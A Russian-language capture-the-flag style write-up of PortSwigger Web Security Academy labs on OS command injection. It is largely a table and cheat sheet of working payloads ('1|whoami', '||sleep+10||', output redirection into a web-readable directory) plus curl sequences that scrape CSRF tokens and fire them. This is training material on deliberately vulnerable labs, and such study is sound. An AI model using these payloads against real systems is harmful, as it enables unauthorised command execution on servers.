# OS Command Injection — все техники (3/5 лабов)

**Platform:** PortSwigger WSA | **Category:** Web / Command Injection | **Difficulty:** Apprentice–Practitioner | **Date:** 2026-05-17 | **Status:** ✅

> Пропущены: blind-out-of-band и blind-out-of-band-data-exfiltration (требуют Burp Collaborator)

---

## Суть

Приложение передаёт пользовательский ввод напрямую в shell. Через разделители команд (`|`, `||`, `;`, `&`) можно выполнить произвольный код. Blind-варианты не дают прямого вывода — используем time delay или перенаправление вывода.

---

## Лабы и пейлоады

| Лаб | Эндпоинт | Параметр | Пейлоад |
|-----|----------|----------|---------|
| Simple | `POST /product/stock` | `storeId` | `1\|whoami` |
| Blind — time delay | `POST /feedback/submit` | `email` | `test@x.com\|\|sleep+10\|\|` |
| Blind — output redirect | `POST /feedback/submit` | `email` | `x@x.com\|\|whoami>/var/www/images/out.txt\|\|` |

---

## Эксплуатация

### 1. Simple
```bash
curl -X POST https://<lab>/product/stock \
  -d "productId=1&storeId=1|whoami"
# Ответ: peter-SueGne (текущий пользователь)
```

### 2. Blind — time delay
```bash
CSRF=$(curl -s -c c.txt https://<lab>/feedback | grep -oP '(?<=name="csrf" value=")[^"]+')
curl -c c.txt -b c.txt -X POST https://<lab>/feedback/submit \
  -d "csrf=$CSRF&name=x&email=x%40x.com||sleep+10||&subject=x&message=x"
# Ответ приходит через ~10 секунд — blind RCE подтверждён
```

### 3. Blind — output redirection
```bash
CSRF=$(curl -s -c c.txt https://<lab>/feedback | grep -oP '(?<=name="csrf" value=")[^"]+')
# Шаг 1: редиректим вывод в web-доступную директорию
curl -c c.txt -b c.txt -X POST https://<lab>/feedback/submit \
  -d "csrf=$CSRF&name=x&email=x%40x.com||whoami>/var/www/images/out.txt||&subject=x&message=x"

# Шаг 2: читаем результат через /image
curl https://<lab>/image?filename=out.txt
# Ответ: peter-gmW6U1
```

---

## Вывод

- Разделители команд: `|`, `||`, `;`, `&`, `&&` — пробовать все, если один не работает
- Blind time-delay: `sleep 10` или `ping -c 10 127.0.0.1` — подтверждает выполнение
- Blind output redirect: нужна директория с web-доступом (`/var/www/images/`) — читаем через `/image?filename=`
- CSRF токен обновлять перед каждым POST на /feedback

---

## Пейлоады на будущее

```bash
# Базовый (с выводом)
1|whoami
1;whoami
1||whoami

# Blind time delay
email=x%40x.com||sleep+10||
email=x%40x.com;sleep+10;

# Blind output redirection
email=x%40x.com||whoami>/var/www/images/out.txt||

# Читать файл
curl https://<lab>/image?filename=out.txt

# Windows
1|whoami
1&whoami
```

---

## References
- https://portswigger.net/web-security/os-command-injection
